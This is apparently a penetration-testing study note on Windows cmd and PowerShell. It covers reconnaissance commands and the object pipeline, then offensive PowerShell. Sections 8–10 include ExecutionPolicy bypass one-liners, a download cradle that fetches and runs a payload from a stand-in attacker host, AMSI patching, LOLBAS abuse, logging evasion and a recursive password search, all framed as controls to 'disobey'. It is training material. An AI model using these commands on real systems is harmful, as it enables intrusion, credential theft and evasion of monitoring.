---
title: "Windows — Command Line and PowerShell"
theme: "Systems / Windows"
level: "Foundational → Intermediate"
language: en
related_rooms:
  - "Windows Command Line"
  - "Windows PowerShell"
tags: [windows, cmd, powershell, cmdlet, lolbas, amsi, scripting, reconnaissance]
updated: 2026-09-20
---

# Windows — Command Line and PowerShell

> **In one sentence.** On Windows, everything you do with a mouse can be done at the
> keyboard — and it is **at the keyboard** that you operate on a target, enumerate, move
> laterally and evade defences. PowerShell is both Windows's most powerful administration
> tool **and** the favourite offensive weapon: it lives on every machine, it reaches the
> whole system, and it runs in memory.

**Guiding analogy.** `cmd` is a screwdriver: simple, direct, it does the basic job.
**PowerShell is a full workshop** wired into all of Windows's plumbing — it handles not text
but **objects**, it drives the system, the network, the registry, Active Directory. To the
operator, it is the master key already inside the house.

---

## 1. Two shells, two worlds

| | `cmd.exe` (Command Prompt) | PowerShell |
|---|---|---|
| Era | MS-DOS legacy | Modern (2006), built on .NET |
| Handles | **Text** | Structured **objects** |
| Power | Basic | Full access to the system and .NET |
| Offensive | Quiet, always present | Very powerful, but watched (AMSI, logging) |

> **The reflex.** You often enumerate with both: `cmd` for classic, quiet commands,
> PowerShell for power. Knowing how to switch (`powershell` from cmd, `cmd` from PowerShell)
> is automatic.

---

## 2. System reconnaissance (cmd)

The historic commands, present on **every** Windows machine — thus usable on any target
without bringing anything:

```cmd
whoami                     :: who am I
whoami /priv               :: MY PRIVILEGES (crucial for escalation)
whoami /groups             :: my groups
systeminfo                 :: OS, version, installed patches, domain
hostname                   :: machine name
ver                        :: Windows version
set                        :: environment variables (secrets, paths)
echo %USERNAME%            :: current user
net user                   :: list local accounts
net user Administrator     :: details of an account
net localgroup             :: local groups
net localgroup Administrators  :: who is a local admin
query user                 :: open sessions
```

> **Think like an operator — `systeminfo` and `whoami /priv`.** `systeminfo` lists the
> **installed hotfixes**: comparing that list to known Windows CVEs reveals applicable
> escalation exploits (this is what `wesng`/*Windows Exploit Suggester* does). `whoami
> /priv` reveals golden privileges: `SeImpersonatePrivilege` (the classic of the "Potato"
> exploits → SYSTEM), `SeBackupPrivilege` (reading protected files). Two innocuous commands
> that chart the road to SYSTEM.

---

## 3. Networking (cmd)

```cmd
ipconfig /all              :: full network config (IP, MAC, DNS, domain)
arp -a                     :: ARP table (known neighbour machines)
route print                :: routing table
netstat -ano               :: active connections + PID (listening services)
netstat -anob              :: same with the program name
nslookup target.local      :: DNS resolution
net view                   :: machines visible on the network
net share                  :: shares of THIS machine
net use \\target\C$        :: connect to a remote share
ping -n 1 target           :: test a host's presence
```

> **Think like an operator.** `netstat -ano` reveals **internal services** listening only
> locally — targets once on the machine. `arp -a` and `net view` map the **network
> neighbourhood** for lateral movement. `net use \\DC\C$` tests access to administrative
> shares (`C$`, `ADMIN$`) — the SMB propagation vector.

---

## 4. Files, disks, processes (cmd)

```cmd
dir                        :: list (dir /A = all, dir /R = ADS streams, dir /S = recursive)
cd C:\Users                :: change directory
type file.txt              :: display a file (Windows's cat)
copy / move / del          :: copy / move / delete
where cmd.exe              :: locate an executable (Windows's which)
tree /F                    :: directory tree
findstr "password" *.txt   :: search text (Windows's grep)
findstr /S /I "password" *.*  :: recursive (/S), case-insensitive (/I)

tasklist                   :: running processes (Windows's ps)
tasklist /svc              :: with associated services
taskkill /PID 1337 /F      :: kill a process (/F = force)
sc query                   :: list services
sc qc service_name         :: a service's config (the binary path!)
schtasks /query /fo LIST   :: scheduled tasks
```

> **Think like an operator — `findstr` and `sc qc`.** `findstr /S /I "password" *.*`
> recursively combs a whole tree for cleartext passwords (config files, scripts, notes). `sc
> qc <service>` reveals a service's **binary path**: an **unquoted path with spaces**
> (`C:\Program Files\...`) is exploitable (*unquoted service path* → escalation). Scheduled
> tasks (`schtasks`) are, like Linux cron, a spot for persistence and escalation.

---

## 5. PowerShell: the object model

The fundamental break: PowerShell returns not **text** but **objects** with properties. So
you can filter and sort cleanly, without text hacking.

Commands are called **cmdlets**, in the **`Verb-Noun`** pattern:

```powershell
Get-Process                :: list processes (objects!)
Get-Service                :: list services
Get-ChildItem              :: list a folder (= ls / dir), aliases: gci, ls, dir
Set-Location C:\Users      :: change directory (= cd)
Get-Content file.txt       :: display a file (= cat), aliases: gc, cat
Get-Help Get-Process       :: help (= man)
Get-Command *network*      :: find a cmdlet
```

> **The comfort of aliases.** PowerShell provides **aliases** to Unix and cmd commands:
> `ls`, `cat`, `cp`, `mv`, `pwd`, `cd` work. Handy for a Linux reflex — but in clean scripts
> you write the full cmdlet (`Get-ChildItem`).

---

## 6. The PowerShell pipeline: filtering and sorting objects

Like the Linux pipe (chapter 01), but you pass **objects**, not text:

```powershell
# The 5 most memory-hungry processes
Get-Process | Sort-Object WS -Descending | Select-Object -First 5

# A specific service
Get-Service | Where-Object { $_.Status -eq "Running" -and $_.Name -like "*ssh*" }

# Everything a cmdlet outputs (an object's properties)
Get-Process | Get-Member

# Export to CSV for analysis
Get-Process | Export-Csv procs.csv
```

The four manipulation cmdlets to know by heart:

| Cmdlet | Role | Linux equivalent |
|---|---|---|
| `Where-Object` | Filter by a condition | `grep` |
| `Select-Object` | Pick properties / the first N | `cut` / `head` |
| `Sort-Object` | Sort | `sort` |
| `Measure-Object` | Count, sum, average | `wc` |

> **`$_`, the key variable.** In a `Where-Object`, `$_` represents the **current object** of
> the pipeline. `Where-Object { $_.Status -eq "Running" }` = "keep the objects whose Status
> property is Running". It is the heart of filtering.

---

## 7. System and network reconnaissance (PowerShell)

```powershell
Get-LocalUser                          :: local accounts (objects)
Get-LocalGroupMember Administrators    :: members of the admin group
Get-ComputerInfo                       :: exhaustive system info
Get-NetIPConfiguration                 :: network config
Get-NetTCPConnection                   :: connections (= netstat)
Get-NetFirewallRule                    :: firewall rules
Get-HotFix                             :: installed patches (= applicable CVEs)
Get-ScheduledTask                      :: scheduled tasks
Get-Process | Where-Object CPU -gt 100 :: real-time process analysis
```

> **Think like an operator — PowerShell for AD.** The `ActiveDirectory` module makes
> PowerShell a formidable domain recon tool: `Get-ADUser -Filter *` (every domain account),
> `Get-ADComputer`, `Get-ADGroupMember "Domain Admins"` (the most precious accounts). This
> is the recon that precedes BloodHound (see [[04-windows-fundamentals]]).

---

## 8. PowerShell scripting

```powershell
# Variables and loops
$targets = "10.10.10.1","10.10.10.2","10.10.10.3"
foreach ($ip in $targets) {
    if (Test-Connection -Count 1 -Quiet $ip) {
        Write-Host "$ip is online" -ForegroundColor Green
    }
}

# Run a script
powershell -File script.ps1
powershell -ExecutionPolicy Bypass -File script.ps1
```

> **Disobey — the ExecutionPolicy is not security.** Windows shows "running scripts is
> disabled on this system" (*ExecutionPolicy Restricted*). This is **not** a security
> boundary, just a guardrail against mistakes. You bypass it trivially:
>
> ```powershell
> powershell -ExecutionPolicy Bypass -File script.ps1   :: ignore it
> powershell -c "IEX(Get-Content script.ps1 -Raw)"      :: run without 'launching' a file
> Get-Content script.ps1 | powershell -                 :: via the pipeline
> ```
>
> It is the archetype of the displayed constraint you disobey: Microsoft itself documents
> that the ExecutionPolicy "does not restrict determined users".

---

## 9. Think like an operator — offensive PowerShell

PowerShell is prized by attackers for three reasons: it is **everywhere**, it is
**powerful**, and it runs **in memory** (fewer traces on disk).

**The *download cradle*** — fetch and run a payload without ever writing it to disk:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://attacker/payload.ps1')
# IEX = Invoke-Expression: executes the downloaded string, in memory
```

The go-to technique: nothing on disk, less grip for antivirus. Hence the defensive
counter: **AMSI**.

> **AMSI and its bypass.** The **AMSI** (*Antimalware Scan Interface*) gives Defender a
> window into the content **actually executed**, even downloaded in memory and obfuscated.
> It is what made PowerShell "loud". Attackers counter by **patching AMSI in memory**
> (neutralising the `AmsiScanBuffer` function) before loading their code. A permanent race
> between evasion and detection — developed on the defensive side in [[22-defensive-soc]].

**LOLBAS** (*Living Off the Land Binaries And Scripts*) — the Windows counterpart of chapter
01's LOTL: using Windows's **legitimate, signed** binaries for malicious actions, so as to
bring nothing detectable. `certutil` downloads files, `mshta` runs remote script, `regsvr32`
loads remote DLLs, `bitsadmin` transfers files. The **lolbas-project.github.io** site
catalogues them all.

> **Logging, the blind spot closed.** Modern PowerShell versions log **everything** (*Script
> Block Logging*, *Module Logging*, *Transcription*). What the attacker runs can be fully
> recorded. Hence two offensive tactics: downgrade PowerShell to **version 2** (without that
> logging) when possible, or avoid PowerShell in favour of C# / binaries. On the defender's
> side, enabling these logs is one of the most cost-effective measures there is.

---

## 10. Disobey

- **You are told "running scripts is disabled".** `-ExecutionPolicy Bypass`, `IEX`, the
  pipeline: three ways to ignore it. It was never security.
- **You are told "that file isn't there" (`dir`).** `dir /A /R` reveals hidden files and ADS
  streams. The default display is a choice, not a truth.
- **You are told "you need to install a tool for that".** No: `certutil`, `bitsadmin`,
  `mshta`, PowerShell already do everything — download, execute, transfer. Living off the
  land (LOLBAS) is refusing to bring what already exists and would stand out.
- **You are told "Defender blocks malicious scripts".** It inspects via AMSI; you patch
  AMSI. Detection watches a door; you go through the window you cut in the door itself.

> **Principle.** On Windows, power and surveillance live in the **same tool**: PowerShell
> gives everything, and logs everything. The operator exploits it by knowing precisely what
> is seen and what is not — memory vs disk, v2 vs v5, the signed binary vs the suspicious
> script. Mastery is knowing exactly where the detection line runs, and operating just on
> the other side of it.

---

## Key takeaways

1. **`whoami /priv`** and **`systeminfo`**: the road to SYSTEM (golden privileges, missing-
   patch CVEs).
2. **`findstr /S /I "password" *.*`**: the secret harvest in one command.
3. **PowerShell handles objects**: `Where-Object`/`Select-Object`/`Sort-Object` with `$_`.
4. **`Get-ADUser`, `Get-ADGroupMember`**: Active Directory reconnaissance.
5. **The download cradle** (`IEX ... DownloadString`) runs in memory, without touching disk.
6. **AMSI** watches real execution; bypassing it is a standard offensive step.
7. **LOLBAS**: `certutil`, `mshta`, `bitsadmin` — living off legitimate binaries.
8. **The ExecutionPolicy is not security** — three trivial bypasses.

---

## See also

- [[04-windows-fundamentals]] — accounts, registry, Active Directory, built-in security
- [[01-linux-command-line]] — the Linux counterpart (pipe, redirection, LOTL)
- [[22-defensive-soc]] — detection: PowerShell logging, AMSI on the blue side
- [[10-shells-and-reverse-shells]] — getting a PowerShell reverse shell
- Room notes: [[../rooms/windows-command-line]], [[../rooms/windows-powershell]]
